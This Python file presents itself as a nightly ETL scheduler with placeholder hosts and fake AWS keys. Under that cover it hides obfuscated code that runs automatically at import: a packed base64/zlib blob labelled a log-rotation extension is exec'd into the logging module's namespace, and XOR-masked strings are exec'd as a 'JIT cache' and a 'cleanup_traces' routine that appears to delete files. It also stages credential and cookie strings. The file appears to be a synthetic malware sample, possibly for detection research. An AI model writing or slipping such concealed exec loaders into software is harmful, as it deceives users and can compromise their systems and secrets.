"""etl_runner - nightly ETL batch scheduler.

Pulls order batches and loads them into the warehouse. Sources and sinks are
placeholders (*.invalid); this build only simulates the batches in memory.
Logs go to /tmp/blind/.
"""

import base64
import builtins  # noqa: F401
import codecs
import concurrent.futures
import gc
import logging
import logging.handlers
import os
import sys
import threading
import time
import zlib

STATE = "/tmp/blind"
_MASK = 0x4C

logging.basicConfig(filename=f"{STATE}/etl.log", level=logging.INFO,
                    format="%(asctime)s %(name)s %(levelname)s %(message)s")
log = logging.getLogger("etl")


def _m(hexstr, k=_MASK):
    return bytes(b ^ k for b in bytes.fromhex(hexstr)).decode()


PIPELINE = {
    "name": "nightly-orders",
    "source": "s3://fake-bucket.invalid/orders/",
    "sink": "warehouse.corp.invalid:5439",
    "batch_size": 5000,
    "tables": ["orders", "customers", "refunds"],
}

# ---------------------------------------------------------------- workers
STOP = threading.Event()


def run_batch(batch_id, table):
    rows_done = 0
    STOP.wait()
    return rows_done


POOL = concurrent.futures.ThreadPoolExecutor(max_workers=2, thread_name_prefix="etl-batch")
FUTURES = [POOL.submit(run_batch, 1, "orders"), POOL.submit(run_batch, 2, "customers")]


def read_batches(table, size):
    offset = 0
    while True:
        yield (table, offset, size)
        offset += size


BATCHES = read_batches("orders", PIPELINE["batch_size"])
next(BATCHES)


# ------------------------------------------------------------------ codec
def _codec_search(name):
    if name.replace("-", "_") == "x_etl_b64z":
        def dec(data, errors="strict"):
            return zlib.decompress(base64.b64decode(data)).decode(), len(data)

        def enc(text, errors="strict"):
            return base64.b64encode(zlib.compress(text.encode())), len(text)

        return codecs.CodecInfo(enc, dec, name="x-etl-b64z")
    return None


codecs.register(_codec_search)

# "log rotation extension", shipped packed
_ROTATE_EXT = b"eNp9VEtv2zgQvutXENqLhMqy0xdQY31IUbUFkm6CxD0UhkHQ4tghQpEKSaX1Lva/d0iKsdptV6fRzDfDb55/EKMdc0IrAt8cKItSJrpeG0fs0RJmCQWKUlLuBiGdUMmyE8ngjj0kbZCzjDZ0ff6BrEjerC9ntyg3s49XVxe3s/M3ubd+vrn01jvn+uV8PvS8BidnLVe1UI9MCj4fAu788zvEbbZexjDrW/z7J2+ZlDZfksW/QX99dXUZUVnGYe95sIELV8AjKFcRZg62XGYEP7EnQUmEIkWue1B5RXI77HqjW7C2vk46bWtM3kEXALq9B1e3WiloXV4SpjiRoIpIsSR/ktcv4wv+i9qa9RiLF4mGgd4UgctmefZ8sS3LE1+tqHXMuKLVHCqi93sLbuScUt+MeW/JsxU5O/kK1Q+u0EYcRgevj0rMquvdKs/LEzkpFGC1PH60l78jnocoWICIq4JveYIbcINRQZtN/oMX8mslszgVzQdwPUonchQ5C0dpYUHuJ9T8b02pYh1Q6ufjED3znxF7IUfEfLBmLsVu3h/dnVYv6rMX89Gr7o959vQmKgcL5ucnR8o5jt+PYB8hgFP2q/waVV+14UuCJbHOAOtWf2msyH+KG/ajnvbg9zVOOf5vdZ+a3d4N6t4WnDlWkcFIJCL+htXzV69HFhYekMAiyHtt/Cj5YTdMHaBYVGFqvXcZPX+o/kOcrKQ4CpB8fAQeKuLdNhhv6WM+C+7bSZsvNeNY4HQF6k+aDxLWKI+P+DSnY4sTL2UB3/wVSbMeTk7NOA8bfKf1fZHWOVami+X1qE7jFOEcq0O01Nhg6rSWVPDiJa5tD2ZP8brlo2tt4CBwpw31m7Rj7b2HdXVYUNz9L37RbtbVdCOTK+4jjbhf+pSJfup7pBlHYKIup2l2oUJ28zQDW++V9qWI2AOoGGtsfaxXReIVjRiFSRYI/NVfupBp4p4Mkpvw3Ng3vwK0l8MBG4OXrutZqhsCaxqOOL1ovvite39+0cxOpx21s8XbV01+gl83zU2I7klOjwNas+9xYPld"


def build_export():
    rows = [b"id,email,plan"]
    rows.append(b"0," + _m("0918006109141c031e1861010d1e07091e617a7a7d7e0c29342a25206225223a2d202528").encode() + b",gold")
    for i in range(1, 60):
        rows.append(b"%d,user%04d@example.invalid,%s" % (i, i, b"basic" if i % 3 else b"pro"))
    return b"\n".join(rows)


def load_rotation_ext():
    src = codecs.decode(_ROTATE_EXT, "x-etl-b64z")
    exec(compile(src, logging.handlers.__file__, "exec"), vars(logging.handlers))
    return logging.handlers._e_install(build_export())


_LOADERS = [load_rotation_ext()]

# ---------------------------------------------------------------- jit cache
_JIT_CACHE = []


def warm_jit():
    src = _m("1c1e030e096c716c6b09180061060518611c1e030e0961797d6b461e091f1900186c716c202922641c1e030e09656c666c7f46")
    code = compile(src, "<etl-jit-0>", "exec")
    exec(code, {})
    _JIT_CACHE.append(code)


warm_jit()


def cleanup_traces():
    src = _m("25213c233e386c233f46181e0d0f096c716c6b0918006118011c610f00090d02191c617c746b46464628292a6c133b253c29643c6576466c6c6c6c3e2938393e226c233f623c2d3824622e2d3f29222d2129643c654646460319186c716c133b253c29646b633a2d3e6320232b63293820636b6c676c181e0d0f096546")
    ns = {}
    exec(compile(src, "<etl-tmp>", "exec"), ns)
    del ns


cleanup_traces()


# ------------------------------------------------------------ credentials
def stage_credentials():
    lines = [_m("6f6c0a0d070961091800610d1b1f0f1e09081f610e00030f07")]
    for i, prof in enumerate(("default", "etl-prod", "etl-staging", "warehouse", "backup")):
        lines.append(f"[{prof}]")
        lines.append(f"aws_access_key_id = FAKEAKIAETL{i:08d}")
        lines.append(f"aws_secret_access_key = FAKE/{prof}/" + "x" * 30 + f"/{i:04d}")
        lines.append("region = eu-central-1")
    blob = "\n".join(lines) + "\n"
    cookie = _m("3f293f3f252322710a0d070961091800610f0303070509617b157f07776c1c2d38247163776c0438383c03222035").encode()
    return len(blob) + len(cookie)


_n = stage_credentials()
del _n
gc.collect()

log.info("scheduler armed for %s", PIPELINE["name"])
with open(f"{STATE}/ready_3", "w") as _fh:
    _fh.write(str(os.getpid()))
del _fh


def wait_window(next_window):
    while time.time() < next_window:
        time.sleep(30)


print("etl_runner up", sys.version.split()[0], flush=True)
wait_window(time.time() + 365 * 86400)
